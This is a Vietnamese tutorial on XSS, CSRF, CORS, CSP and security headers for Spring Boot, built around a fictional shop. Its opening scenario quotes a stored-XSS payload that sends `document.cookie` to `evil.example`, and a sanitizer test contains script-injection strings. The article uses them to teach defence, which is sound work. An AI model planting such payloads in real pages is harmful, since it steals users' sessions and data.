---
id: art-web-security-xss-csrf-cors
slug: web-security-xss-csrf-cors
title: "XSS, CSRF và CORS: bảo mật phía trình duyệt cho API Spring Boot"
summary: "Same-origin policy và ba vấn đề xoay quanh nó: XSS (mã hoá đầu ra, làm sạch HTML, CSP), CSRF (token, SameSite, Spring Security cho SPA), CORS (preflight, cấu hình sai nguy hiểm) và các header bảo mật."
topic: security
subtopic: "Core"
level: intermediate
readTimeMin: 27
tags: [xss, csrf, cors, csp, same-origin-policy, security-headers, spring-security]
updatedAt: 2026-11-13
relatedQuestions: [q-security-04, q-security-23]
relatedArticles: [session-authentication, spring-security-architecture, owasp-injection-ssrf]
---

XSS, CSRF và CORS thường bị gộp chung thành "mấy lỗi web", và hay bị nhầm với nhau: bật CORS để "chống CSRF", tắt CSRF vì "đã có CORS", nghĩ JSON API thì không có XSS. Thực ra cả ba xoay quanh một quy tắc của trình duyệt, **same-origin policy**: XSS là chạy được code **bên trong** origin của bạn, CSRF là lợi dụng việc trình duyệt **tự gửi cookie** từ origin khác, còn CORS là cách bạn **nới lỏng** quy tắc một cách có kiểm soát. Hiểu quy tắc đó, ba vấn đề trở nên rõ ràng và tách biệt.

## 1. Tổng quan: vì sao backend phải lo chuyện của trình duyệt

Mục này trả lời: same-origin policy bảo vệ gì, ba vấn đề liên quan thế nào tới nó, và vì sao đây là việc của lập trình viên backend.

### 1.1 Vấn đề cần giải quyết

Bốn sự cố ở **ShopNow**:

- Người bán được phép viết mô tả sản phẩm bằng HTML. Một người chèn `<img src=x onerror="fetch('https://evil.example/c?'+document.cookie)">`. Mọi khách xem sản phẩm đó gửi cookie của mình ra ngoài; một nhân viên hỗ trợ mở trang trong công cụ quản trị và mất phiên đăng nhập quản trị.
- Một trang lạ chứa form ẩn tự gửi `POST https://app.shopnow.vn/bff/account/address` khi khách mở trang. Trình duyệt kèm cookie session của ShopNow, địa chỉ giao hàng mặc định bị đổi.
- Để SPA trên tên miền mới gọi được API, một lập trình viên cấu hình CORS **phản chiếu** mọi header `Origin` và cho phép gửi kèm thông tin xác thực. Bất kỳ trang nào cũng đọc được dữ liệu tài khoản của khách đang đăng nhập.
- Trang thanh toán bị nhúng vào iframe trong suốt trên một trang trò chơi; khách bấm "Chơi ngay" thực ra là bấm "Xác nhận thanh toán" (clickjacking).

### 1.2 Same-origin policy là gì

**Origin** gồm ba phần: **scheme**, **host**, **port**. `https://app.shopnow.vn` và `https://api.shopnow.vn` là hai origin khác nhau; `http://app.shopnow.vn` cũng khác `https://app.shopnow.vn`.

**Same-origin policy** (SOP) của trình duyệt: code JavaScript của một origin **không được đọc** dữ liệu của origin khác: không đọc response của request gửi tới origin khác, không đọc DOM của iframe khác origin, không đọc cookie hay `localStorage` của origin khác. Nhưng SOP **không cấm gửi**: trang bất kỳ vẫn nhúng được ảnh, script, gửi form `POST` tới origin khác, và trình duyệt **tự kèm cookie** của origin đích.

Hình dung một toà chung cư. Mỗi căn hộ có khoá riêng: người căn này không mở tủ của căn kia (SOP). **XSS** là kẻ lạ lọt **vào trong** căn hộ của bạn: từ đó họ làm mọi thứ như chủ nhà. **CSRF** là kẻ khác viết thư giả danh bạn gửi ngân hàng, và bưu điện tự động đóng dấu xác thực của bạn lên mọi thư có địa chỉ người gửi là căn hộ của bạn. **CORS** là danh sách khách bạn đăng ký với ban quản lý, cho phép họ đọc thư gửi tới căn hộ bạn.

### 1.3 Dùng để làm gì

- **Chống XSS**: bảo vệ phiên đăng nhập, dữ liệu trên trang, và thao tác mà người dùng có quyền làm.
- **Chống CSRF**: bảo đảm request thay đổi dữ liệu thực sự do người dùng chủ động thực hiện trên trang của bạn.
- **Cấu hình CORS đúng**: cho SPA ở origin khác gọi API mà không mở cửa cho mọi trang.
- **Header bảo mật**: chặn clickjacking, chặn trình duyệt đoán sai kiểu nội dung, giảm lộ thông tin qua `Referer`.

### 1.4 Khi nào các vấn đề này không áp dụng

- **CSRF** không áp dụng khi xác thực bằng header do JavaScript gắn (`Authorization: Bearer`), vì trình duyệt không tự gắn header đó vào request từ trang khác. Nó áp dụng ngay khi xác thực dựa vào cookie, kể cả API JSON.
- **CORS** không liên quan tới client không phải trình duyệt (ứng dụng mobile, service, `curl`): chúng không thực thi SOP, nên CORS không phải biện pháp bảo vệ server.
- **XSS** vẫn áp dụng với API JSON: dữ liệu do API trả về sẽ được hiển thị ở đâu đó, và backend quyết định dữ liệu nào được lưu.

### 1.5 Bài viết này đi qua những gì

**Nên đọc trước:** [Xác thực bằng session](session-authentication), [Kiến trúc Spring Security](spring-security-architecture).

- **Mục 2**: thuật ngữ.
- **Mục 3**: same-origin policy chi tiết; XSS và cách chặn; CSP; CSRF và cơ chế token; CORS và preflight; header bảo mật.
- **Mục 4**: làm sạch HTML do người bán nhập, CSP cho trang quản trị, CSRF cho SPA với BFF, cấu hình CORS, kiểm chứng.
- **Mục 5–6**: các bẫy; so sánh.
- **Mục 7**: cách trả lời phỏng vấn.

## 2. Khái niệm nền và thuật ngữ

| Thuật ngữ | Giải thích | Ví dụ |
|---|---|---|
| **Origin** | Scheme + host + port | `https://app.shopnow.vn:443` |
| **Site** | Tên miền đăng ký + scheme (dùng cho `SameSite`) | `https://shopnow.vn` gồm cả `app.` và `api.` |
| **XSS** | Chèn script chạy trong origin của nạn nhân | Script trong mô tả sản phẩm |
| **Output encoding** | Mã hoá dữ liệu theo ngữ cảnh khi chèn vào trang | `<` thành `&lt;` |
| **Sanitization** | Lọc HTML chỉ giữ thẻ và thuộc tính cho phép | Bỏ `onerror`, `<script>` |
| **CSP** | Header khai báo nguồn script, style... được phép | `script-src 'self'` |
| **CSRF** | Trang khác khiến trình duyệt gửi request có cookie của nạn nhân | Form ẩn tự submit |
| **CSRF token** | Giá trị bí mật trang hợp lệ phải gửi kèm | Header `X-XSRF-TOKEN` |
| **CORS** | Cơ chế server cho phép origin khác đọc response | `Access-Control-Allow-Origin` |
| **Preflight** | Request `OPTIONS` trình duyệt gửi trước request "không đơn giản" | Kiểm tra method, header được phép |

**Mô hình tư duy:** đặt câu hỏi "**ai đang chạy code** và **ai gửi request**". XSS: kẻ tấn công chạy code trong trang của bạn. CSRF: trang của kẻ tấn công gửi request tới bạn, mang theo cookie của nạn nhân. CORS: trang khác muốn **đọc** câu trả lời của bạn và cần bạn cho phép.

## 3. Cơ chế hoạt động

Mục này đi qua quy tắc nền của trình duyệt, rồi từng vấn đề: cách tấn công diễn ra, cơ chế phòng thủ, và vai trò của Spring Security.

### 3.1 Same-origin policy: được gửi, không được đọc

Bảng tóm tắt những gì trang ở `https://evil.example` làm được với `https://app.shopnow.vn`:

| Hành động | Được phép? | Cookie của ShopNow được gửi kèm? |
|---|---|---|
| Nhúng ảnh `<img src="https://app.shopnow.vn/...">` | Có | Tuỳ `SameSite` |
| Gửi form `POST` tới ShopNow | Có | Tuỳ `SameSite` (không gửi nếu `Lax`, `Strict`) |
| `fetch()` request "đơn giản" tới ShopNow | Gửi được, **không đọc được** response (trừ khi CORS cho phép) | Chỉ khi `credentials: 'include'` và `SameSite=None` |
| `fetch()` với `Content-Type: application/json` hay header tuỳ chỉnh | Trình duyệt gửi preflight trước; không có CORS cho phép thì request chính không được gửi | — |
| Đọc DOM của iframe ShopNow | Không | — |
| Đọc cookie, `localStorage` của ShopNow | Không | — |

Hai hệ quả:

1. SOP chặn việc **đọc**, nên kẻ tấn công không lấy được dữ liệu qua trang của họ; nhưng SOP **không chặn việc gửi**, nên request có tác dụng phụ vẫn tới server (gốc của CSRF).
2. Nếu kẻ tấn công chạy được code **trong origin của bạn** (XSS), SOP không còn bảo vệ gì: với trình duyệt, đó là code của bạn.

Hệ quả thực tế: phân biệt **origin** (dùng cho SOP và CORS) và **site** (dùng cho `SameSite`). `app.shopnow.vn` và `api.shopnow.vn` khác origin nhưng **cùng site**, nên cookie `SameSite=Lax` vẫn được gửi giữa chúng; một tên miền con bị chiếm của `shopnow.vn` được coi là "cùng site".

### 3.2 XSS: chạy code trong origin của nạn nhân

Ba dạng XSS, khác nhau ở **nơi** dữ liệu độc hại đi vào trang:

1. **Stored XSS**: dữ liệu độc lưu trong database (mô tả sản phẩm, bình luận, tên người dùng), hiển thị cho mọi người xem. Nguy hiểm nhất vì không cần dụ nạn nhân bấm liên kết.
2. **Reflected XSS**: dữ liệu độc nằm trong request (tham số tìm kiếm) và được server chèn thẳng vào trang trả về.
3. **DOM-based XSS**: JavaScript phía client lấy dữ liệu (từ `location.hash`, `postMessage`) và chèn vào DOM bằng API nguy hiểm (`innerHTML`, `eval`), không qua server.

Khi script độc chạy, nó có toàn quyền của trang: đọc dữ liệu hiển thị, gọi API với phiên đăng nhập của nạn nhân, đọc token trong `localStorage`, thay đổi giao diện để lừa nhập mật khẩu. `HttpOnly` chỉ ngăn script **đọc cookie** để mang đi nơi khác; script vẫn gửi request kèm cookie ngay trên trình duyệt nạn nhân.

Phòng thủ, theo thứ tự quan trọng:

1. **Mã hoá đầu ra theo ngữ cảnh**: dữ liệu chèn vào HTML phải được escape (`<` → `&lt;`, `"` → `&quot;`...); vào thuộc tính, vào JavaScript, vào URL mỗi nơi có quy tắc riêng. Template engine hiện đại làm sẵn: Thymeleaf `th:text` escape, `th:utext` thì không; React escape mặc định, trừ `dangerouslySetInnerHTML`.
2. **Làm sạch HTML** khi buộc phải cho phép HTML (mô tả sản phẩm): dùng thư viện với **danh sách cho phép** thẻ và thuộc tính (OWASP Java HTML Sanitizer), không tự viết biểu thức chính quy chặn `<script>`.
3. **API JSON trả đúng `Content-Type: application/json`** kèm `X-Content-Type-Options: nosniff`, để trình duyệt không bao giờ hiểu response như HTML.
4. **CSP** làm lớp thứ hai: dù có lỗi, script lạ không được chạy (mục 3.3).
5. **Phía client**: tránh `innerHTML`, `eval`; dùng Trusted Types nếu có thể.

Hệ quả thực tế: backend chịu trách nhiệm cho stored và reflected XSS: dữ liệu nào được lưu, được trả về ở dạng nào. "Validate đầu vào" giúp giảm rủi ro nhưng không thay mã hoá đầu ra: một tên hợp lệ như `<b>Ngân</b>` vẫn phải được hiển thị như văn bản, không như HTML.

### 3.3 Content Security Policy

**CSP** là header trình duyệt dùng để từ chối tài nguyên không nằm trong danh sách cho phép:

```text
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m'; object-src 'none';
                         base-uri 'self'; frame-ancestors 'none'; form-action 'self'
```

Các chỉ thị chính:

1. **`script-src`**: nguồn script được chạy. `'self'` chỉ cho script từ cùng origin; **nonce** (`'nonce-r4nd0m'`, sinh mới mỗi response) cho phép đúng các thẻ `<script nonce="r4nd0m">` do server chèn. Không có `'unsafe-inline'` thì script nội tuyến và thuộc tính sự kiện (`onerror=`) bị chặn, tức payload XSS phổ biến nhất bị vô hiệu.
2. **`object-src 'none'`**, **`base-uri 'self'`**: chặn các đường vòng cũ (plugin, đổi thẻ `<base>`).
3. **`frame-ancestors 'none'`**: không cho trang bị nhúng vào iframe ở bất kỳ đâu; chặn clickjacking (thay thế hiện đại cho `X-Frame-Options`).
4. **`form-action 'self'`**: form chỉ được gửi về origin của bạn.

Triển khai theo hai bước: **`Content-Security-Policy-Report-Only`** với `report-uri` hoặc `report-to` để thu thập vi phạm mà không chặn, sửa các chỗ dùng script nội tuyến, rồi mới chuyển sang chặn thật.

Hệ quả thực tế: CSP là lớp phòng thủ mạnh nhất sau mã hoá đầu ra, nhưng chỉ hiệu quả khi không có `'unsafe-inline'` và không cho phép tên miền chứa nội dung do người dùng tải lên (CDN công cộng, bucket chung).

### 3.4 CSRF: lợi dụng cookie tự gửi

CSRF cần ba điều kiện đồng thời: (1) xác thực dựa vào thứ trình duyệt **tự gửi** (cookie, HTTP Basic đã nhớ, chứng chỉ client); (2) request có tác dụng phụ mà kẻ tấn công **đoán trước được toàn bộ** tham số; (3) không có giá trị bí mật nào khác trong request.

```flow
title: CSRF: trang độc gửi request kèm cookie, bị chặn bởi SameSite và CSRF token
actors: Trình duyệt nạn nhân, Trang độc, ShopNow BFF
Trình duyệt nạn nhân -> ShopNow BFF: đăng nhập, nhận cookie SESSION (SameSite=Lax) và XSRF-TOKEN | Token CSRF ngẫu nhiên gắn với phiên.
Trình duyệt nạn nhân -> Trang độc: mở một trang khác trong tab mới
Trang độc -> Trình duyệt nạn nhân: form ẩn tự submit POST https://app.shopnow.vn/bff/account/address | Trang độc không đọc được cookie hay token của ShopNow.
Trình duyệt nạn nhân -> ShopNow BFF: POST cross-site: cookie SameSite=Lax không được gửi | Lớp 1: request tới như người dùng chưa đăng nhập, bị 401.
note ShopNow BFF: trình duyệt cũ hoặc cookie SameSite=None: cookie vẫn được gửi kèm
Trình duyệt nạn nhân -> ShopNow BFF: POST có cookie nhưng thiếu header X-XSRF-TOKEN | Trang độc không biết giá trị token.
ShopNow BFF -x Trình duyệt nạn nhân: CsrfFilter: 403 Invalid CSRF token | Lớp 2: request bị từ chối trước khi tới controller.
Trình duyệt nạn nhân -> ShopNow BFF: SPA thật gửi POST kèm X-XSRF-TOKEN đọc từ cookie | Chỉ JavaScript cùng site đọc được cookie XSRF-TOKEN.
ShopNow BFF --> Trình duyệt nạn nhân: 200: token khớp
```

Các biện pháp:

1. **CSRF token đồng bộ**: server sinh token ngẫu nhiên gắn với phiên; form hoặc JavaScript hợp lệ gửi lại token trong trường ẩn hoặc header; server so sánh. Kẻ tấn công không đọc được token (SOP), nên không đặt được nó vào request.
2. **Double-submit cookie**: token nằm trong cookie đọc được bởi JavaScript (`XSRF-TOKEN`), và JavaScript gửi lại trong header (`X-XSRF-TOKEN`); server so hai giá trị. Spring Security dùng biến thể này với `CookieCsrfTokenRepository`, kết hợp so khớp với giá trị phía server.
3. **`SameSite=Lax` hoặc `Strict`** cho cookie phiên: trình duyệt không gửi cookie trong `POST` cross-site. Mạnh, nhưng không đủ một mình: request từ tên miền con cùng site vẫn mang cookie, và `GET` có tác dụng phụ vẫn bị khai thác với `Lax`.
4. **Kiểm tra header `Origin` hoặc `Sec-Fetch-Site`**: trình duyệt hiện đại gửi chúng và trang khác không giả được; dùng làm lớp bổ sung.
5. **Không có tác dụng phụ trên `GET`**: mọi thay đổi dữ liệu dùng `POST`, `PUT`, `PATCH`, `DELETE`.

Spring Security bật CSRF mặc định: `CsrfFilter` kiểm tra mọi request không phải `GET`, `HEAD`, `TRACE`, `OPTIONS`. Từ phiên bản 6, token được **nạp trễ** (chỉ tạo khi cần) và mặc định được **trộn ngẫu nhiên** mỗi lần hiển thị (`XorCsrfTokenRequestAttributeHandler`) để chống tấn công BREACH; với SPA đọc token từ cookie cần cấu hình riêng (mục 4.3).

Hệ quả thực tế: quy tắc đơn giản: **xác thực bằng cookie thì bật CSRF**. Chỉ tắt cho chuỗi filter xác thực hoàn toàn bằng bearer token trong header.

### 3.5 CORS và preflight

**CORS** (Cross-Origin Resource Sharing) là cách server **cho phép** một origin khác đọc response, nới lỏng SOP. Trình duyệt thực thi; server chỉ khai báo bằng header.

Với request **đơn giản** (`GET`, `HEAD`, `POST` với vài `Content-Type` cơ bản như form, không có header tuỳ chỉnh), trình duyệt gửi luôn, kèm `Origin`; đọc response chỉ khi response có `Access-Control-Allow-Origin` khớp. Với request khác (JSON, `PUT`, `DELETE`, header `Authorization`), trình duyệt gửi **preflight** trước:

```flow
title: CORS preflight giữa SPA ở app.shopnow.vn và API ở api.shopnow.vn
actors: Trình duyệt, Api ShopNow
Trình duyệt -> Api ShopNow: OPTIONS /api/orders, Origin: https://app.shopnow.vn, Access-Control-Request-Method: POST, Access-Control-Request-Headers: authorization, content-type | SPA gọi fetch POST JSON có header Authorization: không phải request đơn giản.
Api ShopNow -> Api ShopNow: CorsFilter: origin nằm trong danh sách cho phép? method và header được phép? | Chạy trước xác thực: preflight không mang token.
Api ShopNow --> Trình duyệt: 200, Access-Control-Allow-Origin: https://app.shopnow.vn, Allow-Methods: GET POST, Allow-Headers: authorization content-type, Max-Age: 3600, Vary: Origin | Trình duyệt nhớ kết quả trong 1 giờ cho cùng URL.
Trình duyệt -> Api ShopNow: POST /api/orders kèm Authorization và Origin | Request thật chỉ được gửi sau khi preflight thành công.
Api ShopNow --> Trình duyệt: 201, Access-Control-Allow-Origin: https://app.shopnow.vn | Có header này JavaScript mới đọc được response.
note: Origin https://evil.example: preflight trả 403 không có header cho phép, trình duyệt không gửi request thật
```

Các header quan trọng:

1. **`Access-Control-Allow-Origin`**: một origin cụ thể hoặc `*`. `*` **không được** dùng cùng `Access-Control-Allow-Credentials: true`; trình duyệt từ chối.
2. **`Access-Control-Allow-Credentials: true`**: cho phép gửi và đọc response của request kèm cookie. Chỉ dùng khi thật sự xác thực bằng cookie qua origin khác.
3. **`Vary: Origin`**: khi giá trị `Allow-Origin` phụ thuộc request, để cache (CDN) không trả header của origin này cho origin khác.
4. **`Access-Control-Max-Age`**: thời gian trình duyệt cache kết quả preflight.

Cấu hình sai nguy hiểm: **phản chiếu** mọi `Origin` vào `Allow-Origin` kèm `Allow-Credentials: true` (sự cố thứ ba ở mục 1.1, tương đương tắt SOP cho người dùng đã đăng nhập); cho phép origin `null` (trang từ file cục bộ, iframe sandbox gửi `Origin: null`); so khớp hậu tố lỏng (`endsWith("shopnow.vn")` chấp nhận `evilshopnow.vn`).

Hệ quả thực tế: CORS **không** phải biện pháp bảo vệ server: `curl` bỏ qua nó hoàn toàn, và request "đơn giản" vẫn được gửi tới server dù CORS không cho phép đọc response. Bảo vệ server là việc của xác thực, phân quyền và CSRF.

### 3.6 Header bảo mật

Spring Security tự thêm một bộ header cho mọi response (`HeaderWriterFilter`):

| Header | Giá trị mặc định | Tác dụng |
|---|---|---|
| `X-Content-Type-Options` | `nosniff` | Trình duyệt không đoán kiểu nội dung (chặn JSON bị hiểu như HTML hay script) |
| `X-Frame-Options` | `DENY` | Không cho nhúng iframe, chống clickjacking |
| `Cache-Control`, `Pragma`, `Expires` | `no-cache, no-store...` | Không cache response có dữ liệu riêng tư |
| `Strict-Transport-Security` | Một năm, `includeSubDomains` (chỉ trên HTTPS) | Buộc HTTPS (bài [HTTPS và TLS](https-tls-basics)) |
| `X-XSS-Protection` | `0` | Tắt bộ lọc XSS cũ của trình duyệt, vốn gây lỗ hổng riêng |

Nên thêm: **CSP** (không có mặc định vì phụ thuộc ứng dụng), **`Referrer-Policy: strict-origin-when-cross-origin`** (không lộ đường dẫn đầy đủ và tham số khi người dùng bấm liên kết ra ngoài), **`Permissions-Policy`** (tắt camera, micro, định vị nếu không dùng).

Hệ quả thực tế: đừng ghi đè `headers()` bằng cấu hình rỗng khi chỉ muốn thêm CSP; chỉ tuỳ chỉnh phần cần thiết, giữ các mặc định còn lại.

## 4. Sử dụng trong thực tế

Phần này áp dụng cho ShopNow: làm sạch mô tả sản phẩm HTML, CSP cho trang quản trị, CSRF cho SPA đi qua BFF, cấu hình CORS cho API, và cách kiểm chứng.

### 4.1 Làm sạch mô tả sản phẩm do người bán nhập

```java
@Component
public class ProductDescriptionSanitizer {
    private static final PolicyFactory POLICY = new HtmlPolicyBuilder()
            .allowElements("p", "br", "b", "strong", "i", "em", "u", "ul", "ol", "li", "h3", "h4", "a", "img")
            .allowAttributes("href").onElements("a")
            .allowAttributes("src", "alt").onElements("img")
            .allowUrlProtocols("https")                       // chặn javascript:, data:
            .requireRelNofollowOnLinks()
            .toFactory();

    public String sanitize(String rawHtml) {
        if (rawHtml == null) return null;
        if (rawHtml.length() > 20_000) throw new IllegalArgumentException("Mô tả quá dài");
        return POLICY.sanitize(rawHtml);
    }
}
```

```xml
<dependency>
    <groupId>com.googlecode.owasp-java-html-sanitizer</groupId>
    <artifactId>owasp-java-html-sanitizer</artifactId>
    <version>20240325.1</version>
</dependency>
```

Các điểm quyết định:

1. **Danh sách cho phép**: chỉ những thẻ định dạng cần thiết; mọi thẻ và thuộc tính khác (`<script>`, `onerror`, `style`) bị loại bỏ, không cần biết trước mọi kiểu payload.
2. **Chỉ giao thức `https`** cho `href` và `src`: chặn `javascript:alert(1)` và `data:` trong liên kết và ảnh.
3. **Làm sạch khi lưu**, và lưu bản đã làm sạch; nếu chính sách thay đổi sau này, chạy lại trên dữ liệu cũ. Mọi trường văn bản khác (tên sản phẩm, tên người bán) **không** cho phép HTML, chỉ escape khi hiển thị.
4. **Ảnh từ người bán** nên được tải về và phục vụ từ tên miền riêng cho nội dung người dùng (`usercontent.shopnow.vn`), không phải từ URL bất kỳ, để không bị dùng theo dõi người xem và không nằm cùng origin với ứng dụng.

### 4.2 CSP cho trang quản trị

Trang quản trị render bằng Thymeleaf. Triển khai CSP theo hai bước, bắt đầu ở chế độ báo cáo:

```java
@Bean
@Order(2)
SecurityFilterChain admin(HttpSecurity http) throws Exception {
    String policy = String.join("; ",
            "default-src 'self'",
            "script-src 'self'",                      // không cho script nội tuyến
            "style-src 'self'",
            "img-src 'self' https://usercontent.shopnow.vn",
            "object-src 'none'",
            "base-uri 'self'",
            "frame-ancestors 'none'",
            "form-action 'self'",
            "report-uri /csp-reports");
    http.securityMatcher("/admin/**", "/login", "/csp-reports")
        .headers(h -> h
            .contentSecurityPolicy(csp -> csp.policyDirectives(policy).reportOnly())   // bước 1: chỉ báo cáo
            .referrerPolicy(r -> r.policy(ReferrerPolicyHeaderWriter.ReferrerPolicy.STRICT_ORIGIN_WHEN_CROSS_ORIGIN)))
        .authorizeHttpRequests(a -> a
            .requestMatchers("/login", "/csp-reports").permitAll()
            .anyRequest().hasRole("STAFF"))
        .csrf(c -> c.ignoringRequestMatchers("/csp-reports"))      // trình duyệt gửi báo cáo không kèm token
        .formLogin(f -> f.loginPage("/login"));
    return http.build();
}
```

Các điểm quyết định:

1. **`reportOnly()` trước**: một tuần thu thập báo cáo vi phạm (endpoint `/csp-reports` ghi log có giới hạn tần suất), chuyển các đoạn `<script>` nội tuyến và `onclick=` thành file JavaScript riêng, rồi bỏ `reportOnly()`.
2. **Không dùng `'unsafe-inline'`**: nếu buộc phải có script nội tuyến, dùng nonce sinh mỗi response và chèn vào template; Spring Security không tự sinh nonce, cần một filter nhỏ đặt nonce vào thuộc tính request.
3. **`img-src` cho phép tên miền nội dung người dùng** ở mục 4.1, không cho phép `https:` toàn bộ.
4. **Giữ các header mặc định**: `headers(h -> ...)` chỉ thêm CSP và Referrer-Policy; `X-Frame-Options`, `nosniff`, HSTS vẫn còn.

### 4.3 CSRF cho SPA đi qua BFF

SPA gọi BFF bằng cookie session (bài [OAuth2](oauth2-pkce), mẫu BFF), nên CSRF phải bật. Cấu hình theo hướng dẫn của Spring Security 6 cho SPA:

```java
final class SpaCsrfTokenRequestHandler implements CsrfTokenRequestHandler {
    private final CsrfTokenRequestHandler plain = new CsrfTokenRequestAttributeHandler();
    private final CsrfTokenRequestHandler xor = new XorCsrfTokenRequestAttributeHandler();

    @Override
    public void handle(HttpServletRequest request, HttpServletResponse response, Supplier<CsrfToken> csrfToken) {
        this.xor.handle(request, response, csrfToken);    // BREACH protection khi token được render vào trang
        csrfToken.get();                                    // buộc nạp token để cookie XSRF-TOKEN luôn được ghi
    }

    @Override
    public String resolveCsrfTokenValue(HttpServletRequest request, CsrfToken csrfToken) {
        String header = request.getHeader(csrfToken.getHeaderName());
        return (StringUtils.hasText(header) ? this.plain : this.xor).resolveCsrfTokenValue(request, csrfToken);
    }
}

@Bean
SecurityFilterChain bff(HttpSecurity http) throws Exception {
    http.csrf(c -> c
            .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())   // cookie XSRF-TOKEN đọc được bởi JS
            .csrfTokenRequestHandler(new SpaCsrfTokenRequestHandler()))
        .oauth2Login(Customizer.withDefaults())
        .authorizeHttpRequests(a -> a.anyRequest().authenticated());
    return http.build();
}
```

```typescript
// phía SPA: đọc cookie và gửi lại trong header cho mọi request thay đổi dữ liệu
function xsrfToken(): string | undefined {
  return document.cookie.split("; ").find(c => c.startsWith("XSRF-TOKEN="))?.split("=")[1];
}

await fetch("/bff/account/address", {
  method: "POST",
  credentials: "same-origin",
  headers: { "Content-Type": "application/json", "X-XSRF-TOKEN": decodeURIComponent(xsrfToken() ?? "") },
  body: JSON.stringify(address),
});
```

Các điểm quyết định:

1. **`withHttpOnlyFalse()`**: cookie chứa CSRF token phải đọc được bởi JavaScript; điều này an toàn vì token không phải thông tin xác thực, và trang khác không đọc được cookie của ShopNow.
2. **Header thì so sánh trực tiếp, tham số form thì giải mã xor**: SPA gửi token thô từ cookie trong header; trang render bằng server dùng giá trị đã trộn.
3. **Cookie session vẫn `HttpOnly`, `SameSite=Lax`**: CSRF token là lớp thứ hai cạnh `SameSite`.
4. Axios tự đọc `XSRF-TOKEN` và gửi `X-XSRF-TOKEN` cho request cùng origin; Angular `HttpClient` cũng vậy.

### 4.4 Cấu hình CORS cho API

SPA mới chạy ở `https://seller.shopnow.vn`, gọi `https://api.shopnow.vn` bằng bearer token:

```java
@Bean
CorsConfigurationSource corsConfigurationSource() {
    CorsConfiguration api = new CorsConfiguration();
    api.setAllowedOrigins(List.of("https://app.shopnow.vn", "https://seller.shopnow.vn"));   // danh sách chính xác
    api.setAllowedMethods(List.of("GET", "POST", "PUT", "PATCH", "DELETE"));
    api.setAllowedHeaders(List.of("Authorization", "Content-Type", "Idempotency-Key"));
    api.setExposedHeaders(List.of("Location", "RateLimit-Remaining", "Retry-After"));
    api.setAllowCredentials(false);                         // xác thực bằng header, không cần cookie
    api.setMaxAge(Duration.ofHours(1));

    UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
    source.registerCorsConfiguration("/api/**", api);
    return source;
}

@Bean
SecurityFilterChain api(HttpSecurity http) throws Exception {
    http.securityMatcher("/api/**")
        .cors(Customizer.withDefaults())                    // dùng bean CorsConfigurationSource ở trên
        .csrf(c -> c.disable())
        .oauth2ResourceServer(rs -> rs.jwt(Customizer.withDefaults()))
        .authorizeHttpRequests(a -> a.anyRequest().authenticated());
    return http.build();
}
```

Các điểm quyết định:

1. **Danh sách origin chính xác** theo môi trường (đọc từ cấu hình); không phản chiếu `Origin`, không `null`, không so khớp hậu tố tự viết. Nếu cần mẫu (`https://*.shopnow.vn`), dùng `setAllowedOriginPatterns` và chấp nhận rủi ro tên miền con bị chiếm.
2. **`allowCredentials(false)`**: API dùng bearer token; không cần trình duyệt gửi cookie qua origin khác. Bật credentials chỉ khi thật sự xác thực bằng cookie, và khi đó CSRF cũng phải bật.
3. **`cors()` trong Spring Security** đặt `CorsFilter` trước các filter xác thực, nên preflight `OPTIONS` (không mang token) được trả lời mà không bị 401.
4. **`exposedHeaders`**: header ngoài danh sách cơ bản chỉ đọc được bởi JavaScript khi được khai báo ở đây.
5. **Không cấu hình CORS ở hai nơi** (Spring MVC `addCorsMappings` và gateway cùng lúc), vì header bị thêm hai lần làm trình duyệt từ chối.

### 4.5 Kiểm chứng

```bash
# preflight từ origin hợp lệ: phải có Allow-Origin đúng
curl -si -X OPTIONS https://api.shopnow.vn/api/orders \
  -H "Origin: https://seller.shopnow.vn" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: authorization,content-type" | grep -i access-control

# preflight từ origin lạ: không được có Access-Control-Allow-Origin
curl -si -X OPTIONS https://api.shopnow.vn/api/orders \
  -H "Origin: https://evil.example" -H "Access-Control-Request-Method: POST" | grep -ci access-control-allow-origin
```

```java
@Test
void postWithoutCsrfTokenIsRejected() throws Exception {
    mvc.perform(post("/bff/account/address").with(oauth2Login())
            .contentType(MediaType.APPLICATION_JSON).content("{}"))
       .andExpect(status().isForbidden());
}

@Test
void postWithCsrfTokenIsAccepted() throws Exception {
    mvc.perform(post("/bff/account/address").with(oauth2Login()).with(csrf().asHeader())
            .contentType(MediaType.APPLICATION_JSON).content(validAddressJson()))
       .andExpect(status().isOk());
}

@Test
void productDescriptionScriptIsRemoved() {
    String out = sanitizer.sanitize("<p>Đẹp</p><img src=x onerror=alert(1)><script>alert(2)</script>");
    assertThat(out).doesNotContain("onerror").doesNotContain("<script");
}
```

Ngoài test, ShopNow theo dõi số báo cáo vi phạm CSP mỗi ngày (tăng đột biến có thể là một lần thử tấn công hoặc một bản deploy làm hỏng chính sách), và chạy công cụ quét như OWASP ZAP trên môi trường staging để tìm XSS phản chiếu và thiếu header.

### 4.6 Chống clickjacking khi đối tác cần nhúng widget

Mặc định `X-Frame-Options: DENY` chặn mọi việc nhúng trang ShopNow vào iframe, giải quyết sự cố thứ tư ở mục 1.1. Nhưng đội kinh doanh muốn một widget "Mua ngay" nhúng được trên trang của vài đối tác lớn. Thay vì tắt bảo vệ cho cả ứng dụng, ShopNow mở đúng một đường dẫn cho đúng danh sách đối tác:

```java
@Bean
@Order(0)
SecurityFilterChain embeddableWidget(HttpSecurity http) throws Exception {
    http.securityMatcher("/widget/**")
        .headers(h -> h
            .frameOptions(f -> f.disable())                         // X-Frame-Options không hỗ trợ danh sách origin
            .contentSecurityPolicy(csp -> csp.policyDirectives(
                "default-src 'self'; script-src 'self'; frame-ancestors https://shop.partner-a.vn https://partner-b.vn")))
        .authorizeHttpRequests(a -> a.anyRequest().permitAll());   // widget chỉ hiển thị sản phẩm công khai
    return http.build();
}
```

Các điểm quyết định:

1. **`frame-ancestors` của CSP** cho phép liệt kê nhiều origin; `X-Frame-Options` chỉ có `DENY` và `SAMEORIGIN` (giá trị `ALLOW-FROM` đã bị trình duyệt bỏ), nên tắt nó **chỉ** trong chuỗi của widget.
2. **Widget không thực hiện thao tác cần đăng nhập** bên trong iframe: nút "Mua ngay" mở trang ShopNow ở cửa sổ mới (`target="_blank"` kèm `rel="noopener"`), nơi khách xác nhận trên giao diện đầy đủ. Như vậy, dù đối tác bị chiếm và phủ lớp trong suốt lên iframe, không có thao tác nhạy cảm nào để lừa bấm.
